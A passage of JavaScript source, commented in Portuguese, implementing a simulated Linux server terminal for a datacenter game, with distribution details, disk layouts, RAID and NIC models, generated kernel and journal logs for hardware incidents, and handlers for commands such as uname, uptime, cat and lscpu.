/**
 * Terminal simulado: servidores Linux (Ubuntu 24.04 LTS + KVM/libvirt).
 *
 * Tudo vem do estado do jogo: hardware configurado, discos (controladora
 * MegaRAID/PERC), interfaces e cabos do DCIM, VMs dos clientes e incidentes.
 */
(function () {
  const T = DCT.term;
  const EQ = DCT.data.equipment;
  const HW = DCT.data.hw;
  const U = DCT.util;
  const dcim = () => DCT.sim.dcim;
  const vms = () => DCT.sim.vms;
  const { pad, lpad, table, human, hash, z2 } = T;

  // Cada distribuição tem kernel, /etc/os-release, mensagem de login e gerenciador de pacotes próprios.
  const DISTROS = {
    ubuntu: {
      kernel: '6.8.0-45-generic', pretty: 'Ubuntu 24.04.1 LTS', build: '#45-Ubuntu SMP PREEMPT_DYNAMIC Fri Aug 30 12:02:04 UTC 2024', builder: '(buildd@lcy02-amd64-075) (x86_64-linux-gnu-gcc-13 (Ubuntu 13.2.0-23ubuntu4) 13.2.0)', root: '/dev/mapper/ubuntu--vg-ubuntu--lv', pkg: 'apt',
      release: ['PRETTY_NAME="Ubuntu 24.04.1 LTS"', 'NAME="Ubuntu"', 'VERSION_ID="24.04"', 'VERSION="24.04.1 LTS (Noble Numbat)"', 'VERSION_CODENAME=noble', 'ID=ubuntu', 'ID_LIKE=debian', 'HOME_URL="https://www.ubuntu.com/"', 'UBUNTU_CODENAME=noble'],
      welcome: (k) => ['Welcome to Ubuntu 24.04.1 LTS (GNU/Linux ' + k + ' x86_64)', '', ' * Documentation:  https://help.ubuntu.com', ' * Management:     https://landscape.canonical.com', ''],
      repo: ['Hit:1 http://br.archive.ubuntu.com/ubuntu noble InRelease', 'Get:2 http://security.ubuntu.com/ubuntu noble-security InRelease [126 kB]', 'Get:3 http://br.archive.ubuntu.com/ubuntu noble-updates InRelease [126 kB]', 'Fetched 252 kB in 1s (310 kB/s)'],
      suite: 'noble-updates,noble-security',
    },
    debian: {
      kernel: '6.1.0-25-amd64', pretty: 'Debian GNU/Linux 12 (bookworm)', build: '#1 SMP PREEMPT_DYNAMIC Debian 6.1.106-3 (2024-08-26)', builder: '(debian-kernel@lists.debian.org) (gcc-12 (Debian 12.2.0-14) 12.2.0)', root: 'UUID=3f2b7c1e-9a41-4f0e-8d55-6c1f0a2b9e77', pkg: 'apt',
      release: ['PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"', 'NAME="Debian GNU/Linux"', 'VERSION_ID="12"', 'VERSION="12 (bookworm)"', 'VERSION_CODENAME=bookworm', 'ID=debian', 'HOME_URL="https://www.debian.org/"', 'SUPPORT_URL="https://www.debian.org/support"', 'BUG_REPORT_URL="https://bugs.debian.org/"'],
      welcome: (k, host) => ['Linux ' + host + ' ' + k + ' #1 SMP PREEMPT_DYNAMIC Debian 6.1.106-3 (2024-08-26) x86_64', '', 'The programs included with the Debian GNU/Linux system are free software;', 'the exact distribution terms for each program are described in the', 'individual files in /usr/share/doc/*/copyright.', '', 'Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent', 'permitted by applicable law.'],
      repo: ['Hit:1 http://deb.debian.org/debian bookworm InRelease', 'Get:2 http://deb.debian.org/debian bookworm-updates InRelease [55.4 kB]', 'Get:3 http://security.debian.org/debian-security bookworm-security InRelease [48.0 kB]', 'Fetched 103 kB in 1s (142 kB/s)'],
      suite: 'bookworm-security',
    },
    rhel: {
      kernel: '5.14.0-427.13.1.el9_4.x86_64', pretty: 'Red Hat Enterprise Linux 9.4 (Plow)', build: '#1 SMP PREEMPT_DYNAMIC Wed Apr 10 10:29:16 EDT 2024', builder: '(mockbuild@x86-64-01.build.eng.rdu2.redhat.com) (gcc (GCC) 11.4.1 20231218 (Red Hat 11.4.1-3))', root: '/dev/mapper/rhel-root', pkg: 'dnf',
      release: ['NAME="Red Hat Enterprise Linux"', 'VERSION="9.4 (Plow)"', 'ID="rhel"', 'ID_LIKE="fedora"', 'VERSION_ID="9.4"', 'PLATFORM_ID="platform:el9"', 'PRETTY_NAME="Red Hat Enterprise Linux 9.4 (Plow)"', 'ANSI_COLOR="0;31"', 'CPE_NAME="cpe:/o:redhat:enterprise_linux:9::baseos"', 'HOME_URL="https://www.redhat.com/"'],
      welcome: () => ['Register this system with Red Hat Insights: rhc connect', '', 'Example:', '# rhc connect --activation-key <key> --organization <org>', '', 'The rhc client and Red Hat Insights will enable analytics and additional', 'management capabilities on your system.', 'View your connected systems at https://console.redhat.com/insights', '', 'You can learn more about how to register your system', 'using rhc at https://red.ht/registration'],
      repo: [],
      suite: 'rhel-9-for-x86_64-baseos-rpms',
    },
  };
  let CUR = DISTROS.ubuntu;
  let KERNEL = CUR.kernel;
  let DISTRO = CUR.pretty;
  /** Ajusta a distribuição corrente para o host da sessão (chamado em cada comando). */
  function useDistro(dev) {
    const id = dev && dev.config ? DCT.sim.hw.osOf(dev.config).distro : 'ubuntu';
    CUR = DISTROS[id] || DISTROS.ubuntu;
    KERNEL = CUR.kernel;
    DISTRO = CUR.pretty;
    return CUR;
  }

  const uuid = (seed) => { const h = T.code('uuid' + seed, 32, '0123456789abcdef'); return h.slice(0, 8) + '-' + h.slice(8, 12) + '-' + h.slice(12, 16) + '-' + h.slice(16, 20) + '-' + h.slice(20); };
  /** Partições e volumes de cada distribuição (instalação padrão do instalador). */
  function layout(dev) {
    const id = dev && dev.config ? DCT.sim.hw.osOf(dev.config).distro : 'ubuntu';
    const sp = DCT.sim.hw.specs(dev);
    const total = sp.storageGB;
    const rootGB = Math.max(20, total - 3);
    const u = (k) => uuid(dev.id + k);
    if (id === 'debian') {
      return {
        id, rootDev: '/dev/sda2', rootFs: 'ext4', swapDev: '/dev/sda3', bootDev: null,
        parts: [{ name: 'sda1', gb: 0.5, fs: 'vfat', mnt: '/boot/efi', uuid: u('efi').slice(0, 9).toUpperCase().replace(/-/, '').replace(/^(.{4})(.{4}).*/, '$1-$2') }, { name: 'sda2', gb: rootGB, fs: 'ext4', mnt: '/', uuid: u('root') }, { name: 'sda3', gb: 8, fs: 'swap', mnt: '[SWAP]', uuid: u('swap') }],
        lvs: [],
      };
    }
    if (id === 'rhel') {
      return {
        id, rootDev: '/dev/mapper/rhel-root', rootFs: 'xfs', swapDev: '/dev/mapper/rhel-swap', bootDev: '/dev/sda2',
        parts: [{ name: 'sda1', gb: 0.6, fs: 'vfat', mnt: '/boot/efi', uuid: u('efi').slice(0, 9).toUpperCase().replace(/-/, '').replace(/^(.{4})(.{4}).*/, '$1-$2') }, { name: 'sda2', gb: 1, fs: 'xfs', mnt: '/boot', uuid: u('boot') }, { name: 'sda3', gb: total - 1.6, fs: 'LVM2_member', mnt: '', uuid: u('pv') }],
        lvs: [{ name: 'rhel-root', lv: 'root', vg: 'rhel', gb: rootGB, fs: 'xfs', mnt: '/', uuid: u('root'), dm: 0 }, { name: 'rhel-swap', lv: 'swap', vg: 'rhel', gb: 8, fs: 'swap', mnt: '[SWAP]', uuid: u('swap'), dm: 1 }],
      };
    }
    return {
      id, rootDev: '/dev/mapper/ubuntu--vg-ubuntu--lv', rootFs: 'ext4', swapDev: null, swapFile: '/swap.img', bootDev: '/dev/sda2',
      parts: [{ name: 'sda1', gb: 1.05, fs: 'vfat', mnt: '/boot/efi', uuid: u('efi').slice(0, 9).toUpperCase().replace(/-/, '').replace(/^(.{4})(.{4}).*/, '$1-$2') }, { name: 'sda2', gb: 2, fs: 'ext4', mnt: '/boot', uuid: u('boot') }, { name: 'sda3', gb: total - 3.05, fs: 'LVM2_member', mnt: '', uuid: u('pv') }],
      lvs: [{ name: 'ubuntu--vg-ubuntu--lv', lv: 'ubuntu-lv', vg: 'ubuntu-vg', gb: rootGB, fs: 'ext4', mnt: '/', uuid: u('root'), dm: 0 }],
    };
  }

  // ---------------- Hardware ----------------
  const DRIVE_MODEL = {
    ssd_480:   { model: 'KINGSTON SEDC600M480G',        fw: 'SCEKH5.1', sn: '50026B7' },
    ssd_960:   { model: 'SAMSUNG MZ7L3960HCJR-00A07',   fw: 'JXTC404Q', sn: 'S662NE0' },
    ssd_1920:  { model: 'SAMSUNG MZ7L31T9HBLT-00A07',   fw: 'JXTC404Q', sn: 'S6ESNE0' },
    nvme_3840: { model: 'SAMSUNG MZQL23T8HCLS-00A07',   fw: 'GDC5602Q', sn: 'S64HNE0' },
    nvme_7680: { model: 'Micron_7450_MTFDKCC7T6TFR',    fw: 'E2MU200',  sn: '2241394' },
    hdd_2000:  { model: 'ST2000NX0403',                 fw: 'NA07',     sn: 'W46' },
    hdd_2400:  { model: 'SEAGATE ST2400MM0129',         fw: 'C003',     sn: 'WBN' },
  };
  const CONTROLLER = {
    dell_r250: 'PERC H355 Front', dell_r660: 'PERC H755 Front', dell_r760: 'PERC H755 Front',
    hpe_dl360: 'HPE MR416i-o Gen11', hpe_dl385: 'HPE MR416i-o Gen11',
    lenovo_sr650: 'ThinkSystem RAID 940-16i 8GB Flash', smc_as1115: 'MegaRAID 9560-16i 8GB',
    dell_r760xa: 'PERC H965i Front', dell_xe9680: 'PERC H965i Front', dell_xe9680l: 'PERC H965i Front',
    lenovo_sr675: 'ThinkSystem RAID 940-8i 4GB Flash', smc_821ge: 'MegaRAID 9560-16i 8GB',
  };
  const RAID_TYPE = { none: 'JBOD', raid0: 'RAID0', raid1: 'RAID1', raid5: 'RAID5', raid6: 'RAID6', raid10: 'RAID10' };

  function cpuName(cpu) {
    if (cpu.name.startsWith('AMD')) return cpu.name + ' ' + cpu.cores + '-Core Processor';
    return cpu.name.replace('Intel Xeon', 'Intel(R) Xeon(R)').replace(/\+$/, '+');
  }
  const eid = (dev) => (EQ[dev.model].vendor === 'Dell' ? 64 : 252);

  /** Estado de cada baia: Onln | UBad | Rbld (mesma ordem usada na arte do rack). */
  function diskSlots(state, dev) {
    const n = dev.config.driveCount;
    const slots = Array(n).fill('Onln');
    if (DCT.sim.incidents.activeOn(state, dev.id, 'array_failure').length) {
      const tol = HW.raid[dev.config.raid].tolerance;
      for (let i = 0; i <= Math.min(n - 1, tol); i++) slots[i] = 'UBad';
      return { slots, vd: 'OfLn' };
    }
    const incs = DCT.sim.incidents.activeOn(state, dev.id, 'disk_failure');
    const bySlot = [];
    incs.forEach((inc, i) => { const s = inc.slot != null ? inc.slot : i; if (s < n) { slots[s] = inc.status === 'rebuilding' ? 'Rbld' : 'UBad'; bySlot[s] = inc; } });
    const vd = incs.some((i) => i.status !== 'rebuilding') ? 'Dgrd' : incs.length ? 'Rec' : 'Optl';
    return { slots, vd, incs: bySlot };
  }

  // ---------------- Interfaces de rede ----------------
  function nicInfo(dev, ifc) {
    const v = EQ[dev.model].vendor;
    if (ifc.name.startsWith('eno')) {
      return v === 'Supermicro' ? { drv: 'igb', pci: '0000:02:00.' + (ifc.name === 'eno1' ? 0 : 1), vendor: 'Intel', chip: 'Intel Corporation I350 Gigabit Network Connection' }
        : { drv: 'tg3', pci: '0000:04:00.' + (ifc.name === 'eno1' ? 0 : 1), vendor: v, chip: 'Broadcom Inc. and subsidiaries NetXtreme BCM5720 Gigabit Ethernet PCIe' };
    }
    const fn = ifc.name.endsWith('0') ? 0 : 1;
    return ifc.mbps >= 25000 ? { drv: 'mlx5_core', pci: '0000:31:00.' + fn, vendor: 'Mellanox', chip: 'Mellanox Technologies MT2894 Family [ConnectX-6 Lx]' }
      : { drv: 'i40e', pci: '0000:31:00.' + fn, vendor: 'Intel', chip: 'Intel Corporation Ethernet Controller X710 for 10GbE SFP+' };
  }
  const dataIfaces = (dev) => dcim().interfaces(dev).filter((i) => !i.mgmt);
  function ifView(state, dev) {
    const list = [];
    for (const ifc of dataIfaces(dev)) {
      const ps = T.portStatus(state, dev, ifc.name);
      const cabled = !!ps.cable;
      list.push({ name: ifc.name, ifc, up: ps.st === 'connected', cabled, mbps: ps.mbps, mac: T.mac(dev.id + ifc.name, nicInfo(dev, ifc).vendor), cable: ps.cable });
    }
    return list;
  }
  function vmTaps(state, dev) {
    return vms().ofHost(state, dev.id).filter((c) => vms().state(state, c) !== 'shut off');
  }

  // ---------------- Uso de disco ----------------
  function diskUsage(state, dev) {
    const sp = DCT.sim.hw.specs(dev);
    const rootGB = Math.max(20, sp.storageGB - 3);
    const osGB = 14.6;
    const images = U.sum(vms().ofHost(state, dev.id), (c) => c.req.storageGB * 0.62);
    const df = DCT.sim.incidents.activeOn(state, dev.id, 'disk_full')[0];
    let journal = 1.2 + (hash(dev.id) % 28) / 10;
    if (df && !df.freed) journal = Math.max(2.1, rootGB - osGB - images);
    else if (df || dev._vacuumed > state.time.hour - 48) journal = 0.49;
    let used = Math.min(rootGB, osGB + images + journal);
    if (df && !df.freed) used = rootGB;
    return { rootGB, osGB, images, journal, used, full: !!(df && !df.freed), df };
  }

  // ---------------- Logs (dmesg / journalctl) ----------------
  function logEvents(state, dev) {
    const evs = (state.syslog[dev.id] || []).slice();
    return evs;
  }
  /** Converte um evento em linhas { unit, prio, msg, kernel }. */
  function evLines(state, dev, ev) {
    const L = [];
    const k = (msg, prio) => L.push({ unit: 'kernel', prio: prio || 'info', msg, kernel: true });
    const u = (unit, msg, prio) => L.push({ unit, prio: prio || 'info', msg });
    const vmName = (cid) => { const c = state.contracts.find((x) => x.id === cid); return c ? vms().name(state, c) : 'tnt-desconhecida'; };
    const e = eid(dev);
    switch (ev.ev) {
      case 'link-down': case 'link-up': {
        const ifc = dcim().ifaceOf(dev, ev.iface);
        if (!ifc || ifc.mgmt) break;
        const n = nicInfo(dev, ifc);
        if (ev.ev === 'link-down') {
          k(n.drv + ' ' + n.pci + ' ' + ev.iface + ': ' + (n.drv === 'mlx5_core' ? 'Link down' : 'NIC Link is Down'), 'warning');
          k('bond0: (slave ' + ev.iface + '): link status definitely down, disabling slave', 'warning');
        } else {
          k(n.drv + ' ' + n.pci + ' ' + ev.iface + ': ' + (n.drv === 'mlx5_core' ? 'Link up' : 'NIC Link is Up ' + ifc.mbps + ' Mbps Full Duplex, Flow control: ON - receive & transmit'));
          k('bond0: (slave ' + ev.iface + '): link status definitely up, ' + ifc.mbps + ' Mbps full duplex');
        }
        break;
      }
      case 'hw:disk_failure':
        k('megaraid_sas 0000:65:00.0: ' + (4000 + hash(ev.h) % 900) + ' (' + (790000000 + ev.h * 3600) + 's/0x0002/FATAL) - State change on PD 0' + (ev.slot || 0) + '(e0x' + e.toString(16) + '/s' + (ev.slot || 0) + ') from ONLINE(18) to FAILED(11)', 'err');
        k('megaraid_sas 0000:65:00.0: ' + (4001 + hash(ev.h) % 900) + ' (' + (790000000 + ev.h * 3600) + 's/0x0001/CRIT) - VD 00/0 is now DEGRADED', 'crit');
        break;
      case 'ok:disk_failure':
        k('megaraid_sas 0000:65:00.0: State change on PD 0' + (ev.slot || 0) + '(e0x' + e.toString(16) + '/s' + (ev.slot || 0) + ') from REBUILD(14) to ONLINE(18)');
        k('megaraid_sas 0000:65:00.0: VD 00/0 is now OPTIMAL');
        break;
      case 'hw:array_failure':
        k('megaraid_sas 0000:65:00.0: VD 00/0 is now OFFLINE', 'crit');
        k('I/O error, dev sda, sector ' + (100000 + hash(ev.h) % 9000000) + ' op 0x1:(WRITE) flags 0x800 phys_seg 1 prio class 2', 'err');
        k('EXT4-fs error (device dm-0): ext4_journal_check_start:84: comm systemd-journal: Detected aborted journal', 'crit');
        k('EXT4-fs (dm-0): Remounting filesystem read-only', 'crit');
        break;
      case 'hw:memory_ce':
        for (let i = 0; i < 3; i++) k('EDAC MC0: ' + (40 + i * 17) + ' CE memory read error on CPU_SrcID#0_MC#0_Chan#1_DIMM#0 (channel:1 slot:0 page:0x' + ((hash(ev.h) + i * 7) % 0xfffff).toString(16) + ' offset:0x0 grain:32 syndrome:0x0 - err_code:0x0000:0x009f)', 'warning');
        u('rasdaemon[1102]', 'Corrected memory errors on DIMM ' + (ev.info || 'A1') + ' exceeded threshold (per-page offlining enabled)', 'warning');
        break;
      case 'hw:memory_failure':
        k('mce: [Hardware Error]: Machine check events logged', 'emerg');
        k('EDAC MC0: 1 UE memory read error on CPU_SrcID#0_MC#0_Chan#1_DIMM#0 (channel:1 slot:0 page:0x' + (hash(ev.h) % 0xfffff).toString(16) + ' syndrome:0x0 - err_code:0x0000:0x0090)', 'emerg');
        k('Kernel panic - not syncing: Fatal machine check', 'emerg');
        break;
      case 'hw:vm_crash':
        u('libvirtd[1873]', "internal error: guest '" + vmName(ev.info) + "' crashed: pvpanic event received (kernel panic in the guest)", 'err');
        u('libvirtd[1873]', "Domain '" + vmName(ev.info) + "' state changed to crashed (panicked)", 'warning');
        break;
      case 'ok:vm_crash':
        u('systemd-machined[1201]', 'New machine qemu-' + (hash(ev.h) % 40 + 2) + '-' + vmName(ev.info) + '.');
        break;
      case 'hw:disk_full': {
        u('systemd-journald[612]', 'Failed to write entry (21 items, 812 bytes), ignoring: No space left on device', 'err');
        for (const c of vms().ofHost(state, dev.id)) {
          u('qemu-system-x86_64[' + (2200 + hash(c.id) % 900) + ']', vms().name(state, c) + ": block I/O error in device 'libvirt-1-format': No space left on device (28)", 'err');
          u('libvirtd[1873]', "Domain '" + vms().name(state, c) + "' paused due to I/O error (enospc)", 'warning');
        }
        break;
      }
      case 'hw:gpu_failure': {
        const n = (dev.config && dev.config.gpuCount) || 8;
        const bus = busOf(n, ev.slot || 0);
        if (dev.config && dev.config.gpu === 'mi300x') {
          k('amdgpu 0000:' + bus + ':00.0: amdgpu: device lost from bus!', 'err');
          k('amdgpu 0000:' + bus + ':00.0: amdgpu: GPU reset begin!', 'warning');
          k('amdgpu 0000:' + bus + ':00.0: amdgpu: GPU reset(1) failed', 'err');
        } else {
          k('pcieport 0000:' + bus.replace(/.$/, '0') + ':01.0: AER: Uncorrected (Fatal) error received: 0000:' + bus + ':00.0', 'err');
          k("NVRM: Xid (PCI:0000:" + bus + ":00): 79, pid='<unknown>', name=<unknown>, GPU has fallen off the bus.", 'crit');
          k('NVRM: GPU 0000:' + bus + ':00.0: GPU has fallen off the bus.', 'crit');
        }
        break;
      }
      case 'ok:gpu_failure': {
        const bus = busOf((dev.config && dev.config.gpuCount) || 8, ev.slot || 0);
        k('pci 0000:' + bus + ':00.0: [10de:2330] type 00 class 0x030200 PCIe Endpoint');
        k('vfio-pci 0000:' + bus + ':00.0: vgaarb: deactivate vga console');
        break;
      }
      case 'reboot': case 'power-on':
        u('systemd-logind[1022]', 'The system will reboot now!', 'notice');
        break;
      case 'power-off':
        u('systemd-logind[1022]', 'The system will power off now!', 'notice');
        break;
      default: break;
    }
    return L;
  }
  function journalLines(state, dev, opts) {
    const host = T.hostName(dev);
    const out = [];
    const boot = dev.bootAt != null ? dev.bootAt : state.time.hour;
    const bootLine = (h) => ({ t: '-- Boot ' + T.code('boot' + dev.id + h, 32, '0123456789abcdef') + ' --', c: 'dim' });
    const startH = Math.max(0, boot - 72);
    let lastBoot = null;
    const fmt = (h, s, l) => {
      const c = T.clock(h, s);
      const ts = opts.stamp ? opts.stamp(c, h, s) : c.mon + ' ' + z2(c.D) + ' ' + z2(c.hh) + ':' + z2(c.mm) + ':' + z2(c.ss);
      return ts + ' ' + host + ' ' + l.unit + ': ' + l.msg;
    };
    const lines = [];
    // Boot atual
    lines.push({ h: boot, s: 1, l: { unit: 'kernel', prio: 'info', msg: 'Linux version ' + KERNEL + ' ' + CUR.builder + ' ' + CUR.build.split(' ')[0] + ' SMP PREEMPT_DYNAMIC', kernel: true }, boot: true });
    lines.push({ h: boot, s: 41, l: { unit: 'systemd[1]', prio: 'info', msg: 'Started libvirtd.service - libvirt legacy monolithic daemon.' } });
    if (opts.extra) for (const x of opts.extra(boot)) lines.push(x);
    logEvents(state, dev).forEach((ev, i) => {
      if (ev.h < startH) return;
      const evs = evLines(state, dev, Object.assign({ slot: 0 }, ev));
      evs.forEach((l, j) => lines.push({ h: ev.h, s: T.evSec(ev, i) + j, l }));
    });
    // Sessão atual (ssh a partir do NOC)
    const now = T.clock(state.time.hour, 0);
    lines.push({ h: state.time.hour, s: 0, l: { unit: 'sshd[' + (40000 + hash(state.time.hour) % 9999) + ']', prio: 'info', msg: 'Accepted publickey for root from ' + T.NOC.ip + ' port ' + (49152 + hash('p' + state.time.hour) % 16000) + ' ssh2: ED25519 SHA256:q8Yh3vYH0bVr7QZpN6o2c0yR5u1C8XhU2mJk9w3fLzE' } });
    void now;
    lines.sort((a, b) => a.h - b.h || a.s - b.s);
    for (const x of lines) {
      if (opts.kernel && !x.l.kernel) continue;
      if (opts.unit && !x.l.unit.startsWith(opts.unit)) continue;
      if (opts.prio && PRIO.indexOf(x.l.prio) > PRIO.indexOf(opts.prio)) continue;
      if (x.boot) { if (lastBoot !== x.h) { out.push(bootLine(x.h)); lastBoot = x.h; } }
      const c = ['emerg', 'alert', 'crit', 'err'].includes(x.l.prio) ? 'err' : x.l.prio === 'warning' ? 'warn' : null;
      out.push(c ? { t: fmt(x.h, x.s, x.l), c } : fmt(x.h, x.s, x.l));
    }
    return out;
  }
  const PRIO = ['emerg', 'alert', 'crit', 'err', 'warning', 'notice', 'info', 'debug'];

  function dmesgLines(state, dev, human) {
    const boot = dev.bootAt != null ? dev.bootAt : state.time.hour;
    const out = [];
    const ts = (h, s) => '[' + lpad(((h - boot) * 3600 + s + 0.000001 * (hash(h + ':' + s) % 999999)).toFixed(6), 12) + '] ';
    out.push(ts(boot, 0) + 'Linux version ' + KERNEL + ' ' + CUR.builder + ' ' + CUR.build);
    out.push(ts(boot, 0) + 'Command line: BOOT_IMAGE=/vmlinuz-' + KERNEL + ' root=' + CUR.root + ' ro console=tty0 console=ttyS1,115200n8');
    out.push(ts(boot, 2) + 'megaraid_sas 0000:65:00.0: FW provided supportMaxExtLDs: 1\tmax_lds: 64');
    out.push(ts(boot, 3) + 'scsi 0:3:111:0: Direct-Access     ' + pad(CONTROLLER[dev.model].split(' ')[0], 8) + ' ' + pad(CONTROLLER[dev.model].split(' ').slice(1).join(' ').slice(0, 16), 16) + ' 5.24 PQ: 0 ANSI: 5');
    if (dev.config && dev.config.gpu) {
      if (dev.config.gpu === 'mi300x') out.push(ts(boot, 3) + '[drm] amdgpu kernel modesetting enabled.', ts(boot, 3) + 'amdgpu: Virtual CRAT table created for GPU');
      else out.push(ts(boot, 3) + "nvidia: module license 'NVIDIA' taints kernel.", ts(boot, 3) + 'NVRM: loading NVIDIA UNIX x86_64 Kernel Module  550.90.07  Fri May 31 09:35:42 UTC 2024');
      out.push(ts(boot, 3) + 'vfio-pci 0000:' + busOf(dev.config.gpuCount, 0) + ':00.0: enabling device (0000 -> 0002)');
    }
    out.push(ts(boot, 4) + 'bond0: (slave ' + (dataIfaces(dev)[0] || { name: 'eno1' }).name + '): Enslaving as a backup interface with an up link');
    logEvents(state, dev).forEach((ev, i) => {
      if (ev.h < boot) return;
      for (const l of evLines(state, dev, ev)) {
        if (!l.kernel) continue;
        const t = ts(ev.h, T.evSec(ev, i)) + l.msg;
        out.push(['emerg', 'crit', 'err'].includes(l.prio) ? { t, c: 'err' } : l.prio === 'warning' ? { t, c: 'warn' } : t);
      }
    });
    void human;
    return out;
  }

  // ---------------- Comandos ----------------
  const CMDS = ['help', 'hostname', 'uname', 'uptime', 'whoami', 'id', 'date', 'pwd', 'cd', 'ls', 'cat', 'lscpu', 'nproc', 'free', 'df', 'du', 'lsblk',
    'ip', 'ethtool', 'ping', 'traceroute', 'ssh', 'sensors', 'ipmitool', 'dmesg', 'journalctl', 'smartctl', 'storcli', 'storcli64', 'perccli', 'perccli64',
    'virsh', 'ceph', 'pcs', 'crm_mon', 'systemctl', 'top', 'ps', 'kill', 'pkill', 'killall', 'crontab', 'apt', 'rm', 'reboot', 'shutdown', 'poweroff', 'exit', 'logout', 'clear', 'history', 'ifconfig', 'lspci', 'nvidia-smi', 'rocm-smi'];

  function help(env) {
    env.hl('Servidor Ubuntu 24.04 LTS com KVM/libvirt. Comandos úteis:');
    env.lines([
      '  Sistema     uname -a · uptime · lscpu · free -h · top · sensors · cat /etc/os-release',
      '  Discos      df -h · lsblk · du -sh /var/log/* · smartctl --scan · smartctl -a -d megaraid,N /dev/sda',
      '  RAID        ' + raidTool(env.dev) + ' /c0 show · ' + raidTool(env.dev) + ' /c0/eall/sall show rebuild',
      '  Rede        ip -br a · ip a · ip route · ethtool <iface> · ping <host> · traceroute <host>',
      '  Logs        dmesg -T | tail · journalctl -p err · journalctl --disk-usage · journalctl --vacuum-size=500M',
      '  VMs         virsh list --all · virsh dominfo <vm> · virsh start|reset|destroy|resume|shutdown <vm>',
      '  Migração    virsh migrate --live [--copy-storage-all] <vm> qemu+ssh://<host>/system · virsh domjobinfo <vm>',
      '  Cluster     pcs status · pcs node standby|unstandby <host> · ceph -s · ceph health detail · ceph osd tree · ceph df',
      '  Hardware    ipmitool sdr · ipmitool sel list · ipmitool chassis status',
      '  GPUs        nvidia-smi · nvidia-smi -L · nvidia-smi -r -i <gpu> · rocm-smi (AMD) · lspci',
      '  Segurança   apt update · apt list --upgradable · apt upgrade · cat /var/run/reboot-required · ps aux · kill -9 <pid> · crontab -l | -r',
      '  Sessão      ssh <host> · reboot · exit',
      'Pipes: | grep [-i|-v] · | head -n N · | tail -n N · | wc -l',
    ]);
  }
  const raidTool = (dev) => (dev && EQ[dev.model].vendor === 'Dell' ? 'perccli64' : 'storcli64');

  function sh(env) {
    const { state, dev } = env;
    return { state, dev, m: EQ[dev.model], c: dev.config, sp: DCT.sim.hw.specs(dev), host: T.hostName(dev) };
  }

  function cmdUname(env, argv) {
    const { host } = sh(env);
    const a = argv.slice(1).join('');
    if (a.includes('a')) return env.out('Linux ' + host + ' ' + KERNEL + ' ' + CUR.build + ' x86_64 x86_64 x86_64 GNU/Linux');
    if (a.includes('r')) return env.out(KERNEL);
    if (a.includes('n')) return env.out(host);
    return env.out('Linux');
  }
  function load(env) {
    const { state, dev, sp } = sh(env);
    const used = U.sum(vms().ofHost(state, dev.id).filter((c) => vms().state(state, c) === 'running'), (c) => c.req.vcpu);
    const base = used * 0.55 + 0.08;
    const j = (k) => (base * (1 + ((hash(state.time.hour + k + dev.id) % 100) - 50) / 600)).toFixed(2);
    return { l1: j('a'), l5: j('b'), l15: j('c'), util: sp.vcpu ? used / sp.vcpu : 0 };
  }
  function cmdUptime(env, argv) {
    const { state, dev } = sh(env);
    const c = env.now();
    const hrs = Math.max(0, state.time.hour - (dev.bootAt != null ? dev.bootAt : state.time.hour));
    const d = Math.floor(hrs / 24), h = hrs % 24;
    const l = load(env);
    if (argv.includes('-p')) return env.out('up ' + (d ? d + ' days, ' : '') + (h ? h + ' hours, ' : '') + c.mm + ' minutes');
    const up = (d ? d + (d === 1 ? ' day, ' : ' days, ') : '') + (h ? lpad(h, 2) + ':' + z2(c.mm) : c.mm + ' min');
    env.out(' ' + z2(c.hh) + ':' + z2(c.mm) + ':' + z2(c.ss) + ' up ' + up + ',  1 user,  load average: ' + l.l1 + ', ' + l.l5 + ', ' + l.l15);
  }
  function cmdCat(env, argv) {
    const { state, dev, m, c, sp, host } = sh(env);
    const f = argv[1];
    if (!f) return;
    if (f === '/var/run/reboot-required') {
      const pend = DCT.sim.security.ensure(state).advisories.some((a) => a.pending.includes(dev.id));
      return pend ? env.out('*** System restart required ***') : env.err('cat: /var/run/reboot-required: No such file or directory');
    }
    if (f === '/etc/os-release') {
      return env.lines(CUR.release);
    }
    if (f === '/etc/hostname') return env.out(host);
    if (f === '/proc/meminfo') {
      const kb = Math.round(sp.ramGB * 0.983 * 1024 * 1024);
      return env.lines(['MemTotal:       ' + lpad(kb, 10) + ' kB', 'MemFree:        ' + lpad(Math.round(kb * 0.6), 10) + ' kB', 'MemAvailable:   ' + lpad(Math.round(kb * 0.7), 10) + ' kB', 'HugePages_Total:       0']);
    }
    if (f === '/proc/cpuinfo') {
      const cpu = HW.cpus[c.cpu];
      return env.lines(['processor\t: 0', 'vendor_id\t: ' + (cpu.name.startsWith('AMD') ? 'AuthenticAMD' : 'GenuineIntel'), 'model name\t: ' + cpuName(cpu), 'cpu MHz\t\t: ' + (cpu.ghz * 1000).toFixed(3), 'cpu cores\t: ' + cpu.cores, 'flags\t\t: fpu vme de pse tsc msr pae mce cx8 apic sep mtrr pge mca cmov ... ' + (cpu.name.startsWith('AMD') ? 'svm' : 'vmx') + ' ...', '(… ' + (sp.vcpu - 1) + ' processadores omitidos)']);
    }
    if (f === '/proc/mdstat') return env.lines(['Personalities : ', 'unused devices: <none>', '(o RAID é feito pela controladora ' + CONTROLLER[dev.model] + ': use ' + raidTool(dev) + ')']);
    if (f.startsWith('/var/log/syslog') || f.startsWith('/var/log/kern.log')) {
      return env.lines(journalLines(state, dev, { kernel: f.includes('kern') }).filter((l) => !(typeof l === 'object' && l.c === 'dim')));
    }
    void m;
    return env.err('cat: ' + f + ': No such file or directory');
  }
  function cmdLscpu(env) {
    const { c, sp } = sh(env);
    const cpu = HW.cpus[c.cpu];
    const amd = cpu.name.startsWith('AMD');
    env.lines([
      'Architecture:             x86_64',
      '  CPU op-mode(s):         32-bit, 64-bit',
      '  Address sizes:          ' + (amd ? '52 bits physical, 57 bits virtual' : '46 bits physical, 57 bits virtual'),
      '  Byte Order:             Little Endian',
      'CPU(s):                   ' + sp.vcpu,
      '  On-line CPU(s) list:    0-' + (sp.vcpu - 1),
      'Vendor ID:                ' + (amd ? 'AuthenticAMD' : 'GenuineIntel'),
      '  Model name:             ' + cpuName(cpu),
      '    CPU family:           ' + (amd ? 25 : 6),
      '    Thread(s) per core:   ' + (cpu.threads / cpu.cores),
      '    Core(s) per socket:   ' + cpu.cores,
      '    Socket(s):            ' + c.cpuCount,
      '    CPU max MHz:          ' + (cpu.ghz * 1000 + (amd ? 600 : 1500)).toFixed(4),
      '    CPU min MHz:          800.0000',
      'Virtualization features:  ',
